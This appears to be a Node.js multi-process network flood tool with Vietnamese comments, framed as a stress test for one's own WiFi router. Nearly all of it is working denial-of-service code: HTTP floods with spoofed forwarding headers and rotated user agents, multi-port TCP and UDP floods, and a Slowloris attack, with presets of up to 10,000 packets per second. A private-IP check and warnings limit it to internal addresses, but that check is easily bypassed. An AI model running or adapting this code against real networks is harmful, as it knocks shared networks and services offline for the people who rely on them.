#!/usr/bin/env node

const cluster = require('cluster');
const fs = require('fs');
const os = require('os');
const { exec } = require('child_process');
const https = require('https');
const http = require('http');
const net = require('net');
const dgram = require('dgram');
const gradient = require('gradient-string');

// Cấu hình an toàn - chỉ cho phép test mạng nội bộ
const ALLOWED_PRIVATE_RANGES = [
    { start: '192.168.0.0', end: '192.168.255.255' },
    { start: '172.16.0.0', end: '172.31.255.255' },
    { start: '10.0.0.0', end: '10.255.255.255' },
    { start: '127.0.0.1', end: '127.0.0.1' }
];

// Kiểm tra xem IP có phải là mạng nội bộ không
function isPrivateIP(ip) {
    const ipToNum = (ip) => {
        return ip.split('.').reduce((acc, octet) => (acc << 8) + parseInt(octet), 0) >>> 0;
    };
    
    const targetNum = ipToNum(ip);
    
    return ALLOWED_PRIVATE_RANGES.some(range => {
        const startNum = ipToNum(range.start);
        const endNum = ipToNum(range.end);
        return targetNum >= startNum && targetNum <= endNum;
    });
}

// Lấy thông tin WiFi từ hệ thống
async function getWiFiInfo() {
    return new Promise((resolve) => {
        const platform = os.platform();
        let command = '';
        
        if (platform === 'win32') {
            command = 'netsh wlan show interfaces';
        } else if (platform === 'darwin') {
            command = '/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport -I';
        } else {
            command = 'iwconfig 2>/dev/null || nmcli dev wifi';
        }
        
        exec(command, (error, stdout) => {
            if (error) {
                resolve({ connected: false, ssid: null, quality: null });
                return;
            }
            
            let ssid = null;
            let quality = null;
            
            if (platform === 'win32') {
                const ssidMatch = stdout.match(/SSID\s*:\s*(.+)/i);
                const signalMatch = stdout.match(/Signal\s*:\s*(\d+)%/i);
                ssid = ssidMatch ? ssidMatch[1].trim() : null;
                quality = signalMatch ? parseInt(signalMatch[1]) : null;
            } else if (platform === 'darwin') {
                const ssidMatch = stdout.match(/\s+SSID:\s*(.+)/);
                const rssiMatch = stdout.match(/\s+agrCtlRSSI:\s*(-?\d+)/);
                ssid = ssidMatch ? ssidMatch[1].trim() : null;
                quality = rssiMatch ? Math.max(0, Math.min(100, (parseInt(rssiMatch[1]) + 100) * 2)) : null;
            } else {
                const ssidMatch = stdout.match(/ESSID:"(.+?)"/);
                ssid = ssidMatch ? ssidMatch[1] : null;
                quality = 50; // Giá trị mặc định cho Linux
            }
            
            resolve({
                connected: !!ssid,
                ssid: ssid,
                quality: quality
            });
        });
    });
}

// Quét mạng WiFi xung quanh
async function scanWiFiNetworks() {
    return new Promise((resolve) => {
        const platform = os.platform();
        let command = '';
        
        if (platform === 'win32') {
            command = 'netsh wlan show profiles';
        } else if (platform === 'darwin') {
            command = '/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport -s';
        } else {
            command = 'nmcli dev wifi list 2>/dev/null || iwlist scan 2>/dev/null';
        }
        
        exec(command, (error, stdout) => {
            if (error) {
                resolve([]);
                return;
            }
            
            const networks = [];
            const lines = stdout.split('\n');
            
            lines.forEach(line => {
                if (platform === 'win32') {
                    const match = line.match(/All User Profile\s*:\s*(.+)/);
                    if (match) {
                        networks.push({ ssid: match[1].trim(), signal: 'Unknown' });
                    }
                } else {
                    // Cố gắng parse SSID từ output
                    const ssidMatch = line.match(/(\w+[\w\-\s]*)/);
                    if (ssidMatch && ssidMatch[1].length > 2) {
                        networks.push({ ssid: ssidMatch[1].trim(), signal: 'Detected' });
                    }
                }
            });
            
            resolve(networks.slice(0, 10)); // Giới hạn 10 mạng
        });
    });
}

// Lấy gateway router (thường là mục tiêu test)
async function getDefaultGateway() {
    return new Promise((resolve) => {
        const platform = os.platform();
        let command = '';
        
        if (platform === 'win32') {
            command = 'ipconfig | findstr /i "Default Gateway"';
        } else {
            command = 'ip route | grep default || route -n | grep UG';
        }
        
        exec(command, (error, stdout) => {
            if (error) {
                resolve('192.168.1.1'); // Fallback phổ biến
                return;
            }
            
            let gateway = null;
            const lines = stdout.split('\n');
            
            for (const line of lines) {
                const ipMatch = line.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/);
                if (ipMatch) {
                    gateway = ipMatch[1];
                    break;
                }
            }
            
            resolve(gateway || '192.168.1.1');
        });
    });
}

if (cluster.isMaster) {
    const args = process.argv.slice(2);
    
    console.clear();
    console.log(gradient.rainbow('🏠 WiFi Flood Testing Tool - Chỉ dành cho mạng nội bộ'));
    console.log(gradient.rainbow('⚠️  CHỈ SỬ DỤNG ĐỂ TEST MẠNG WIFI CỦA BẠN - KHÔNG SỬ DỤNG CHO MẠNG CÔNG CỘNG'));
    console.log(gradient.rainbow('================================================================================\n'));

    if (args.includes('--help') || args.includes('-h')) {
        console.log(gradient.rainbow('📖 Cách sử dụng:'));
        console.log(gradient.rainbow('  node wifi-flood-test.js [target_ip] [packets_per_second] [duration_seconds] [workers]'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --scan           # Quét mạng WiFi'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --gateway        # Test mạnh (1000 pps, 8 workers)'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --extreme        # Test CỰC MẠNH (10000 pps, 16 workers)'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --info           # Thông tin WiFi hiện tại'));
        console.log(gradient.rainbow('\n📝 Ví dụ:'));
        console.log(gradient.rainbow('  node wifi-flood-test.js 192.168.1.1 500 60 4     # Mild test'));
        console.log(gradient.rainbow('  node wifi-flood-test.js 192.168.1.1 2000 90 8    # Strong test'));
        console.log(gradient.rainbow('  node wifi-flood-test.js 192.168.1.1 5000 120 12  # Very strong'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --gateway                 # Auto strong'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --extreme                 # MAX POWER'));
        console.log(gradient.rainbow('\n💡 Mức độ đề xuất:'));
        console.log(gradient.rainbow('  🟢 WiFi thường: 100-500 pps, 2-4 workers'));
        console.log(gradient.rainbow('  🟡 WiFi tốt: 500-2000 pps, 4-8 workers'));
        console.log(gradient.rainbow('  🔥 WiFi gaming/enterprise: 2000-10000 pps, 8-16 workers'));
        process.exit(0);
    }

    if (args.includes('--scan')) {
        (async () => {
            console.log(gradient.rainbow('🔍 Đang quét mạng WiFi xung quanh...'));
            const networks = await scanWiFiNetworks();
            
            if (networks.length === 0) {
                console.log(gradient.rainbow('❌ Không tìm thấy mạng WiFi nào hoặc không có quyền quét'));
            } else {
                console.log(gradient.rainbow('📶 Các mạng WiFi được phát hiện:'));
                networks.forEach((network, index) => {
                    console.log(gradient.rainbow(`  ${index + 1}. ${network.ssid} (${network.signal})`));
                });
            }
        })();
        return;
    }

    if (args.includes('--info')) {
        (async () => {
            console.log(gradient.rainbow('📊 Đang lấy thông tin WiFi hiện tại...'));
            const wifiInfo = await getWiFiInfo();
            
            if (wifiInfo.connected) {
                console.log(gradient.rainbow(`📶 Đã kết nối WiFi: ${wifiInfo.ssid}`));
                if (wifiInfo.quality !== null) {
                    console.log(gradient.rainbow(`💪 Chất lượng tín hiệu: ${wifiInfo.quality}%`));
                }
            } else {
                console.log(gradient.rainbow('❌ Không kết nối WiFi hoặc không thể lấy thông tin'));
            }
            
            const gateway = await getDefaultGateway();
            console.log(gradient.rainbow(`🚪 Gateway mặc định: ${gateway}`));
        })();
        return;
    }

    if (args.includes('--gateway')) {
        (async () => {
            console.log(gradient.rainbow('🚪 Đang lấy thông tin gateway để test...'));
            const gateway = await getDefaultGateway();
            const wifiInfo = await getWiFiInfo();
            
            console.log(gradient.rainbow(`📶 WiFi hiện tại: ${wifiInfo.ssid || 'Không xác định'}`));
            console.log(gradient.rainbow(`🎯 Gateway target: ${gateway}`));
            
            if (!isPrivateIP(gateway)) {
                console.log(gradient.rainbow('❌ CẢNH BÁO: Gateway không phải là IP nội bộ! Dừng để an toàn.'));
                process.exit(1);
            }
            
            console.log(gradient.rainbow('🚀 Bắt đầu test với cấu hình MẠNH MẼNG...'));
            console.log(gradient.rainbow('💥 MODE: AGGRESSIVE STRESS TEST'));
            
            // Cấu hình mạnh mẽ hơn - tăng gấp 10 lần
            startWiFiFloodTest(gateway, 1000, 60, 8);
        })();
        return;
    }

    if (args.includes('--extreme')) {
        (async () => {
            console.log(gradient.rainbow('💀 EXTREME MODE - CHỈ CHO WIFI CỰC MẠNH'));
            const gateway = await getDefaultGateway();
            
            if (!isPrivateIP(gateway)) {
                console.log(gradient.rainbow('❌ CẢNH BÁO: Gateway không phải là IP nội bộ!'));
                process.exit(1);
            }
            
            console.log(gradient.rainbow('⚠️  SẼ GỬI 10,000 PACKETS/GIÂY TRONG 2 PHÚT!'));
            console.log(gradient.rainbow('⚠️  CHỈ DÀNH CHO WIFI ENTERPRISE/GAMING ROUTER!'));
            
            // Cấu hình cực mạnh
            startWiFiFloodTest(gateway, 10000, 120, 16);
        })();
        return;
    }

    const [targetIp, packetsPerSec, duration, workers] = args;

    if (!targetIp || !packetsPerSec || !duration || !workers) {
        console.log(gradient.rainbow('❌ Thiếu tham số! Sử dụng --help để xem hướng dẫn'));
        process.exit(1);
    }

    // Kiểm tra an toàn
    if (!isPrivateIP(targetIp)) {
        console.log(gradient.rainbow('❌ CẢNH BÁO: IP target không phải là mạng nội bộ!'));
        console.log(gradient.rainbow('   Tool này chỉ được phép test mạng nội bộ (192.168.x.x, 10.x.x.x, 172.16-31.x.x)'));
        console.log(gradient.rainbow('   Điều này nhằm ngăn chặn việc sử dụng sai mục đích.'));
        process.exit(1);
    }

    startWiFiFloodTest(targetIp, parseInt(packetsPerSec), parseInt(duration), parseInt(workers));

    async function startWiFiFloodTest(target, pps, duration, numWorkers) {
        console.log(gradient.rainbow('🔧 Cấu hình WiFi Flood Test:'));
        console.log(gradient.rainbow(`   🎯 Target IP: ${target}`));
        console.log(gradient.rainbow(`   📊 Packets/sec: ${pps}`));
        console.log(gradient.rainbow(`   ⏱️  Duration: ${duration}s`));
        console.log(gradient.rainbow(`   👥 Workers: ${numWorkers}`));
        console.log(gradient.rainbow(`   🌐 Total packets: ${pps * duration}`));

        const wifiInfo = await getWiFiInfo();
        if (wifiInfo.connected) {
            console.log(gradient.rainbow(`   📶 WiFi: ${wifiInfo.ssid} (${wifiInfo.quality || 'Unknown'}%)`));
        }

        console.log(gradient.rainbow('\n⚠️  NHẮC NHỞ: Chỉ test mạng của bạn, không sử dụng cho mạng công cộng!\n'));

        let totalSent = 0;
        let workers = [];

        // Tạo workers
        for (let i = 0; i < numWorkers; i++) {
            const worker = cluster.fork();
            
            worker.on('message', (data) => {
                if (data.type === 'packet_sent') {
                    totalSent++;
                }
            });

            worker.send({
                type: 'start_flood',
                config: {
                    target: target,
                    packetsPerSec: Math.floor(pps / numWorkers),
                    workerId: i + 1
                }
            });

            workers.push(worker);
        }

        // Hiển thị thống kê
        const startTime = Date.now();
        const statsInterval = setInterval(() => {
            const elapsed = Math.floor((Date.now() - startTime) / 1000);
            const remaining = Math.max(0, duration - elapsed);
            const ppsActual = elapsed > 0 ? Math.floor(totalSent / elapsed) : 0;
            
            console.log(gradient.rainbow(
                `📊 Elapsed: ${elapsed}s | Remaining: ${remaining}s | Sent: ${totalSent} | PPS: ${ppsActual}`
            ));
        }, 1000);

        // Dừng sau thời gian quy định
        setTimeout(() => {
            clearInterval(statsInterval);
            workers.forEach(worker => worker.kill());
            
            console.log(gradient.rainbow('\n✅ WiFi Flood Test hoàn thành!'));
            console.log(gradient.rainbow(`📊 Tổng packets đã gửi: ${totalSent}`));
            console.log(gradient.rainbow(`⚡ Packets/giây trung bình: ${Math.floor(totalSent / duration)}`));
            
            process.exit(0);
        }, duration * 1000);
    }

} else {
    // Worker process
    let config = null;
    let isRunning = false;

    process.on('message', (message) => {
        if (message.type === 'start_flood') {
            config = message.config;
            startFloodWorker();
        }
    });

    async function startFloodWorker() {
        if (isRunning) return;
        isRunning = true;

        const { target, packetsPerSec, workerId } = config;
        const delayMs = Math.max(0, Math.floor(1000 / packetsPerSec));
        
        // Tăng gấp đôi connection pool
        const maxConcurrent = Math.max(50, packetsPerSec / 10);
        let activeConnections = 0;

        console.log(gradient.rainbow(`🔥 Worker ${workerId} BẮT ĐẦU ATTACK MẠNH ${target} (${packetsPerSec} pps, ${maxConcurrent} concurrent)`));

        // Tạo connection pool để tái sử dụng
        const connectionPool = [];
        for (let i = 0; i < Math.min(maxConcurrent, 100); i++) {
            connectionPool.push(createPersistentConnection(target));
        }

        while (isRunning) {
            const tasks = [];
            
            // Burst attack - gửi nhiều packets cùng lúc
            const burstSize = Math.min(20, packetsPerSec / 10);
            
            for (let i = 0; i < burstSize && activeConnections < maxConcurrent; i++) {
                activeConnections++;
                
                // Đa dạng hóa attack vectors
                const attackType = Math.random();
                if (attackType < 0.3) {
                    tasks.push(sendAdvancedHTTPFlood(target));
                } else if (attackType < 0.6) {
                    tasks.push(sendMultipleTCPFlood(target));
                } else if (attackType < 0.8) {
                    tasks.push(sendHighVolumeUDPFlood(target));
                } else {
                    tasks.push(sendSlowLorisAttack(target));
                }
            }

            // Thực hiện tất cả attacks đồng thời
            await Promise.all(tasks.map(task => 
                task.finally(() => activeConnections--)
            ));

            process.send({ type: 'packet_sent' });
            
            if (delayMs > 0) {
                await sleep(delayMs);
            }
        }
    }

    function sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    // Tạo persistent connection để tái sử dụng
    function createPersistentConnection(target) {
        const agent = new http.Agent({
            keepAlive: true,
            keepAliveMsecs: 30000,
            maxSockets: Infinity,
            maxFreeSockets: 256
        });
        return agent;
    }

    // Advanced HTTP Flood với nhiều methods và payloads khác nhau
    function sendAdvancedHTTPFlood(target) {
        return new Promise((resolve) => {
            const methods = ['GET', 'POST', 'PUT', 'DELETE', 'HEAD', 'OPTIONS', 'PATCH'];
            const method = methods[Math.floor(Math.random() * methods.length)];
            const paths = ['/', '/index.html', '/api/test', '/admin', '/login', '/search', '/data.json'];
            const path = paths[Math.floor(Math.random() * paths.length)] + '?t=' + Date.now();
            
            const options = {
                hostname: target,
                port: Math.random() > 0.8 ? 443 : 80,
                path: path,
                method: method,
                headers: {
                    'User-Agent': getAdvancedUserAgent(),
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache, no-store, must-revalidate',
                    'Accept': '*/*',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Accept-Language': 'en-US,en;q=0.9,vi;q=0.8',
                    'X-Forwarded-For': getRandomIP(),
                    'X-Real-IP': getRandomIP(),
                    'X-Originating-IP': getRandomIP()
                },
                timeout: 500
            };

            const httpModule = options.port === 443 ? https : http;
            const req = httpModule.request(options, (res) => {
                res.resume();
                resolve();
            });

            req.on('error', () => resolve());
            req.on('timeout', () => {
                req.destroy();
                resolve();
            });

            if (['POST', 'PUT', 'PATCH'].includes(method)) {
                const payloads = [
                    JSON.stringify({test: 'data', timestamp: Date.now(), random: Math.random()}),
                    'test=flood&data=' + Math.random(),
                    '<xml><test>' + Math.random() + '</test></xml>',
                    'A'.repeat(Math.floor(Math.random() * 1000))
                ];
                const payload = payloads[Math.floor(Math.random() * payloads.length)];
                req.write(payload);
            }
            req.end();
        });
    }

    // Multiple TCP connections to different ports
    function sendMultipleTCPFlood(target) {
        const ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 8080, 8443];
        const promises = [];
        
        // Mở 3-5 connections đồng thời đến các ports khác nhau
        const numConnections = Math.floor(Math.random() * 3) + 3;
        
        for (let i = 0; i < numConnections; i++) {
            const port = ports[Math.floor(Math.random() * ports.length)];
            
            promises.push(new Promise((resolve) => {
                const socket = new net.Socket();
                socket.setTimeout(300);
                
                socket.connect(port, target, () => {
                    // Gửi random data
                    const data = Buffer.from('GET / HTTP/1.1\r\nHost: ' + target + '\r\n\r\n');
                    socket.write(data);
                    setTimeout(() => {
                        socket.destroy();
                        resolve();
                    }, 100);
                });
                
                socket.on('error', () => resolve());
                socket.on('timeout', () => {
                    socket.destroy();
                    resolve();
                });
            }));
        }
        
        return Promise.all(promises);
    }

    // High volume UDP flood với packets lớn hơn
    function sendHighVolumeUDPFlood(target) {
        return new Promise((resolve) => {
            const client = dgram.createSocket('udp4');
            const ports = [53, 123, 161, 1900, 5353, 67, 68];
            const promises = [];
            
            // Gửi đến 5 ports khác nhau đồng thời
            for (let i = 0; i < 5; i++) {
                const port = ports[Math.floor(Math.random() * ports.length)];
                
                // Tạo packet lớn hơn (1KB thay vì vài bytes)
                const message = Buffer.alloc(1024);
                message.write('WiFi Flood Test: ' + Date.now() + ' - ' + 'X'.repeat(1000));
                
                promises.push(new Promise((resolveUDP) => {
                    client.send(message, 0, message.length, port, target, () => {
                        resolveUDP();
                    });
                }));
            }
            
            Promise.all(promises).then(() => {
                client.close();
                resolve();
            });
            
            setTimeout(() => {
                client.close();
                resolve();
            }, 300);
        });
    }

    // Slowloris attack - giữ connections mở lâu
    function sendSlowLorisAttack(target) {
        return new Promise((resolve) => {
            const socket = new net.Socket();
            socket.setTimeout(5000);
            
            socket.connect(80, target, () => {
                // Gửi HTTP header không hoàn chỉnh
                socket.write('GET / HTTP/1.1\r\n');
                socket.write('Host: ' + target + '\r\n');
                socket.write('User-Agent: ' + getAdvancedUserAgent() + '\r\n');
                socket.write('Accept: text/html,application/xhtml+xml\r\n');
                
                // Không gửi \r\n\r\n để kết thúc header, giữ connection mở
                let headerCount = 0;
                const interval = setInterval(() => {
                    if (headerCount < 10) {
                        socket.write('X-Header-' + headerCount + ': ' + Math.random() + '\r\n');
                        headerCount++;
                    } else {
                        clearInterval(interval);
                        socket.destroy();
                        resolve();
                    }
                }, 200);
            });
            
            socket.on('error', () => resolve());
            socket.on('timeout', () => {
                socket.destroy();
                resolve();
            });
        });
    }

    function getAdvancedUserAgent() {
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
            'WiFi-Stress-Test-Pro/2.0 (Advanced-Flooding-Engine)',
            'WiFi-Load-Tester/3.0 (High-Performance-Mode)'
        ];
        return userAgents[Math.floor(Math.random() * userAgents.length)];
    }

    function getRandomIP() {
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    }
}